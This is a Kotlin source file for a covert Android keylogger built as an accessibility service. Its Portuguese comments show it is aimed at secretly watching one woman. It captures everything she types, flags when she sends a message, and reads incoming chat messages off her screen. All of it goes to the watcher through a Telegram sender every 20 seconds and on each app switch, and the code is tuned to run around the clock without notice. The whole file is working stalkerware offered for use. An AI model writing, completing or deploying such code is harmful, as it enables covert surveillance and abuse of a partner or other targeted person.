package com.silent.monitor

import android.accessibilityservice.AccessibilityService
import android.os.Handler
import android.os.Looper
import android.view.accessibility.AccessibilityEvent

/**
 * Captura em TEMPO REAL:
 * 1. tudo que ELA digita (eventos de texto do teclado);
 * 2. tudo que APARECE NA TELA dela — inclusive mensagens recebidas com o chat
 *    aberto, quando o WhatsApp suprime a notificação. Quando uma mensagem nova
 *    entra na conversa, a lista rola sozinha e dispara TYPE_WINDOW_CONTENT_CHANGED:
 *    lemos as bolhas visíveis e enviamos só as que são novas (com throttle de 1,5s
 *    por app para não sobrecarregar).
 */
class KeyloggerService : AccessibilityService() {

    private val handler = Handler(Looper.getMainLooper())
    private val buffers = HashMap<String, StringBuilder>()
    private val lastTextByPackage = HashMap<String, String>()
    private val lastScreenScanMs = HashMap<String, Long>()
    /** Última tela (activity) vista por app — dá contexto de "em qual conversa ela estava". */
    private val currentActivity = HashMap<String, String>()

    /** A cada 20 segundos envia o que foi digitado (enviado ao trocar de app também). */
    private val flusher = object : Runnable {
        override fun run() {
            flush()
            handler.postDelayed(this, 20_000)
        }
    }

    override fun onServiceConnected() {
        super.onServiceConnected()
        handler.postDelayed(flusher, 20_000)
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        if (event == null || !TelegramSender.configured(this)) return
        val pkg = event.packageName?.toString() ?: return
        if (pkg == packageName) return // ignora a si mesmo

        when (event.eventType) {
            AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED -> {
                // Em alguns aparelhos (Samsung/One UI) o event.text vem VAZIO;
                // nesse caso lemos o texto do nó focado — senão a digitação some.
                var full = event.text.joinToString("") { it.toString() }
                if (full.isEmpty()) {
                    full = try { event.source?.text?.toString().orEmpty() } catch (_: Exception) { "" }
                }
                if (full.isEmpty()) {
                    full = try { rootInActiveWindow?.findFocus()?.text?.toString().orEmpty() } catch (_: Exception) { "" }
                }
                val last = lastTextByPackage[pkg] ?: ""
                // Campo esvaziou => ela APERTOU ENVIAR: manda o que estava
                // acumulado na hora, marcado como ENVIOU (diferente de rascunho)
                if (full.isEmpty() && last.isNotEmpty()) {
                    val pending = buffers.remove(pkg)
                    lastTextByPackage.remove(pkg)
                    if (pending != null && pending.toString().isNotBlank()) {
                        TelegramSender.sendText(this, "📤 ELA ENVIOU [$pkg]: ${pending.toString().trim()}")
                    }
                }
                // Conta quantos caracteres iniciais são idênticos entre o campo
                // antigo e o novo. Tudo que veio DEPOIS desse ponto é conteúdo
                // novo — isso cobre os 3 casos sem perder nada:
                //  - digitou no final      -> delta = cauda nova
                //  - backspace             -> campo encurtou, delta vazio
                //  - campo zerou/trocou    -> delta = texto inteiro (captura tudo de novo)
                var common = 0
                val maxCommon = minOf(full.length, last.length)
                while (common < maxCommon && full[common] == last[common]) common++
                val buf = buffers.getOrPut(pkg) { StringBuilder() }
                if (full.length > common) {
                    // conteúdo novo no final: captura a cauda
                    buf.append(full.substring(common))
                } else if (last.length > full.length) {
                    // backspace: remove do buffer os caracteres que ela apagou,
                    // para o texto capturado ficar idêntico ao que ela enviou de fato
                    val toRemove = minOf(last.length - common, buf.length)
                    repeat(toRemove) { if (buf.isNotEmpty()) buf.deleteCharAt(buf.length - 1) }
                }
                lastTextByPackage[pkg] = full
            }

            AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED -> {
                // registra a tela atual (contexto: em qual chat/app ela está)
                event.className?.toString()?.let { currentActivity[pkg] = it }
                // trocou de tela/app: envia imediatamente o que estava acumulado,
                // para você ver na hora em vez de esperar os 20s
                flush()
            }

            AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED -> {
                // algo mudou na tela: pode ser uma mensagem RECEBIDA com o chat aberto
                scanScreen(pkg)
            }
        }
    }

    /**
     * Lê os textos visíveis na janela ativa e envia apenas os inéditos.
     * Throttle de 1,5s por app + limite de nós visitados = leve o bastante
     * para rodar 24h sem drenar bateria.
     */
    private fun scanScreen(pkg: String) {
        val now = System.currentTimeMillis()
        val last = lastScreenScanMs[pkg] ?: 0L
        if (now - last < 1_500) return
        lastScreenScanMs[pkg] = now

        val root = try { rootInActiveWindow } catch (_: Exception) { null } ?: return
        val texts = ArrayList<String>()
        var visited = 0
        fun walk(node: android.view.accessibility.AccessibilityNodeInfo?) {
            if (node == null || visited > 80) return
            visited++
            val t = node.text?.toString()
            if (!t.isNullOrBlank() && t.length >= 4) texts.add(t)
            for (i in 0 until node.childCount) walk(node.getChild(i))
        }
        walk(root)

        // manda só o que é novo (dedup entre notificação e tela evita duplicatas)
        val sent = HashSet<String>()
        for (t in texts.distinct()) {
            if (!sent.add(t)) continue
            if (Dedup.isNew("$pkg|$t")) {
                TelegramSender.sendText(this, "👁 NA TELA [$pkg]: $t")
            }
        }
    }

    private fun flush() {
        if (buffers.isEmpty()) return
        val snapshot = HashMap(buffers)
        buffers.clear()
        for ((pkg, sb) in snapshot) {
            val text = sb.toString().trim()
            if (text.isNotEmpty()) {
                // inclui a tela em que ela estava: contexto de "para quem/onde" enviou
                val ctx = currentActivity[pkg]
                val suffix = if (!ctx.isNullOrBlank() && ctx != pkg) " (tela: ${ctx.substringAfterLast('.')})" else ""
                TelegramSender.sendText(this, "✍️ ELA DIGITOU [$pkg]$suffix: $text")
            }
        }
    }

    override fun onInterrupt() { }
}
